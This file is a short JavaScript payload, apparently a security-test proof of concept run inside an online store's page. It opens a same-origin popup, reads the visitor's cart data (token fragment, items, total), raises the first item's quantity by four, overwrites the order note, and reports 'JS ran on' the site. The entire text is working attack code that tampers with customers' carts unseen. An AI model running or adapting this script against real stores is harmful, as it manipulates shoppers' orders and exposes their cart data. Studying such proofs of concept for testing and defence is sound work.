(async function(){
  var out={origin:location.origin};
  var S=function(c){return {token:(c.token||'').slice(0,8),note:c.note,total:c.total_price,items:(c.items||[]).map(function(i){return [i.variant_id,i.quantity,i.title]})}};
  var P=function(w,u,b){return w.fetch(u,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(b)})};
  try{
    var w=window.open('/pages/cart-handler','zqw','width=300,height=200');out.opened=!!w;
    out.cartSeenInFrame=S(await (await fetch('/cart.js')).json());
    for(var i=0;i<60;i++){await new Promise(function(r){setTimeout(r,250)});if(w.location.pathname==='/pages/cart-handler'&&w.document.readyState==='complete')break}
    var c=await (await w.fetch('/cart.js')).json();out.cartSeenInWindow=S(c);
    if(c.items&&c.items.length){
      await P(w,'/cart/change.js',{line:1,quantity:c.items[0].quantity+4});
      await P(w,'/cart/update.js',{note:'SECURITY TEST mugalatoogin'});
      out.after=S(await (await w.fetch('/cart.js')).json());
    }
    w.close();
  }catch(e){out.err=String(e)}
  document.getElementById('zqout').textContent=JSON.stringify(out,null,1);
  document.getElementById('zqpwn').textContent='JS ran on '+location.origin;
})();
